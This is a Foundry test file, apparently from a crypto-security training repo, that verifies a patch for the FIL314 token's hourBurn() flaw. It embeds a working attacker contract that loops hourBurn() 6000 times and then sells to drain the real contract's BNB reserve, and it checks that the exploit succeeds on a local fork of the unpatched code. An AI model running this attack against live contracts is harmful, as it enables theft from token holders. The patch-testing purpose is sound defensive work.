// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for FIL314 (Apr 2024, BSC).
//
// The fix (patch/fix.diff): hourBurn()'s throttle compared the wrong way round
// (`hourBurnTime + 3600 < block.timestamp` returned only when MORE than an hour had
// passed) and bumped hourBurnTime by 3600 per call, so it could be looped thousands
// of times in one transaction. The patched hourBurn() returns while less than an hour
// has passed and latches hourBurnTime to block.timestamp after a burn. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/ERC314.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-04-FIL314_exp --match-path test/FIL314_patch.sol -vv

interface IERC314 {
    function getAmountOut(uint256 value, bool buy) external view returns (uint256);
    function hourBurn() external;
    function transfer(address to, uint256 value) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function ethBalance() external view returns (uint256);
    function hourBurnTime() external view returns (uint256);
    function getReserves() external view returns (uint256, uint256);
}

IERC314 constant FIL = IERC314(0xE8A290c6Fc6Fa6C0b79C9cfaE1878d195aeb59aF);

/// The DeFiHackLabs attack from test/FIL314_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions. Same calls, same constants.
contract FIL314Attacker {
    function run() external payable {
        // buy FIL314 token
        address(FIL).call{value: 0.05 ether}("");
        // deflate the token
        for (uint256 i = 0; i < 6000; i++) {
            FIL.hourBurn();
        }
        for (uint256 i = 0; i < 10; i++) {
            uint256 amount = FIL.getAmountOut(address(FIL).balance, true);
            // sell the token
            FIL.transfer(address(FIL), amount);
        }
    }

    fallback() external payable {}
}

contract FIL314PatchTest is Test {
    uint256 constant SEED = 0.05 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xe8a290c6fc6fa6c0b79c9cfae1878d195aeb59af.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_795_991);
        vm.label(address(FIL), "FIL314");
    }

    function _applyPatch() internal {
        vm.etch(address(FIL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (FIL314Attacker attacker) {
        attacker = new FIL314Attacker{salt: bytes32(uint256(0x314))}();
        vm.deal(address(this), SEED);
    }

    function _logReserves(string memory tag) internal {
        (uint256 eth, uint256 tok) = FIL.getReserves();
        emit log_named_string("--", tag);
        emit log_named_decimal_uint("  ethBalance (BNB reserve)", eth, 18);
        emit log_named_decimal_uint("  token reserve (FIL)", tok, 9);
        emit log_named_decimal_uint("  FIL314 native balance", address(FIL).balance, 18);
    }

    /// Control: the unpatched contract's BNB reserve is drained (same attack, same block).
    function test_vulnerable_exploitDrainsBnbReserve() public {
        FIL314Attacker attacker = _deployAttacker();
        uint256 filBefore = address(FIL).balance;
        _logReserves("vulnerable, before");
        attacker.run{value: SEED}();
        _logReserves("vulnerable, after");
        emit log_named_decimal_uint("vulnerable: attacker BNB", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", address(attacker).balance - SEED, 18);
        emit log_named_decimal_uint("vulnerable: FIL314 lost", filBefore - address(FIL).balance, 18);
        assertGt(address(attacker).balance, SEED + 14 ether, "vulnerable FIL314 should be drained");
    }

    /// Patched: hourBurn() burns nothing, the first oversized sell reverts, nothing leaves FIL314.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        FIL314Attacker attacker = _deployAttacker();
        uint256 filBefore = address(FIL).balance;
        (uint256 ethBefore, uint256 tokBefore) = FIL.getReserves();
        uint256 burnTimeBefore = FIL.hourBurnTime();
        emit log_named_uint("hourBurnTime", burnTimeBefore);
        emit log_named_uint("block.timestamp", block.timestamp);
        _logReserves("patched, before");

        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attacker.run{value: SEED}();

        _logReserves("patched, after");
        assertEq(address(attacker).balance, 0, "attacker gets nothing");
        assertEq(address(this).balance, SEED, "the seed never left (whole attack reverted)");
        assertEq(address(FIL).balance, filBefore, "FIL314 keeps its BNB");
        (uint256 ethAfter, uint256 tokAfter) = FIL.getReserves();
        assertEq(ethAfter, ethBefore, "BNB reserve unchanged");
        assertEq(tokAfter, tokBefore, "token reserve unchanged");
        assertEq(FIL.hourBurnTime(), burnTimeBefore, "hourBurnTime unchanged");

        // The 6,000-call loop on its own burns nothing within the hour either.
        for (uint256 i = 0; i < 6000; i++) {
            FIL.hourBurn();
        }
        (, uint256 tokAfterLoop) = FIL.getReserves();
        emit log_named_decimal_uint("patched: token reserve after 6000 hourBurn()", tokAfterLoop, 9);
        assertEq(tokAfterLoop, tokBefore, "looping hourBurn() within the hour burns nothing");
    }

    /// Patched: the hourly burn still works, exactly once per elapsed hour.
    function test_patched_hourBurnOncePerHour() public {
        _applyPatch();
        uint256 t0 = FIL.hourBurnTime();
        vm.warp(t0 + 3600);
        (, uint256 tok0) = FIL.getReserves();

        FIL.hourBurn();
        (, uint256 tok1) = FIL.getReserves();
        assertEq(tok1, tok0 - (tok0 * 2500) / 1000000, "first call burns 0.25% of the token reserve");
        assertEq(FIL.hourBurnTime(), block.timestamp, "hourBurnTime latched to now");

        FIL.hourBurn();
        FIL.hourBurn();
        (, uint256 tok2) = FIL.getReserves();
        assertEq(tok2, tok1, "further calls in the same hour burn nothing");

        // After a long pause there is still only one burn, no catch-up burst.
        vm.warp(block.timestamp + 10 * 3600);
        FIL.hourBurn();
        FIL.hourBurn();
        (, uint256 tok3) = FIL.getReserves();
        assertEq(tok3, tok2 - (tok2 * 2500) / 1000000, "one burn after a 10-hour pause");
        emit log_named_decimal_uint("token reserve before", tok0, 9);
        emit log_named_decimal_uint("after 1st hour burn", tok1, 9);
        emit log_named_decimal_uint("after pause burn", tok3, 9);
    }

    function _aliceBuyAndSellHalf() internal returns (uint256 bought, uint256 got) {
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);

        vm.prank(alice);
        (bool ok,) = address(FIL).call{value: 1 ether}("");
        assertTrue(ok, "buy");
        bought = FIL.balanceOf(alice);

        uint256 bnbBefore = alice.balance;
        vm.prank(alice);
        FIL.transfer(address(FIL), bought / 2);
        got = alice.balance - bnbBefore;
    }

    /// Patched: an honest buy and sell through the built-in AMM still work, and give
    /// exactly the same amounts as on the original contract (the fix only touches hourBurn()).
    function test_patched_buyAndSellStillWork() public {
        uint256 snap = vm.snapshotState();
        (uint256 boughtOrig, uint256 gotOrig) = _aliceBuyAndSellHalf();
        vm.revertToState(snap);

        _applyPatch();
        (uint256 bought, uint256 got) = _aliceBuyAndSellHalf();
        emit log_named_decimal_uint("alice bought FIL for 1 BNB", bought, 9);
        emit log_named_decimal_uint("alice sold half for BNB", got, 18);
        assertGt(bought, 0, "alice received FIL314");
        assertGt(got, 0, "the sell paid out BNB");
        assertEq(bought, boughtOrig, "buy gives the same amount as on the original contract");
        assertEq(got, gotOrig, "sell pays the same amount as on the original contract");
    }
}
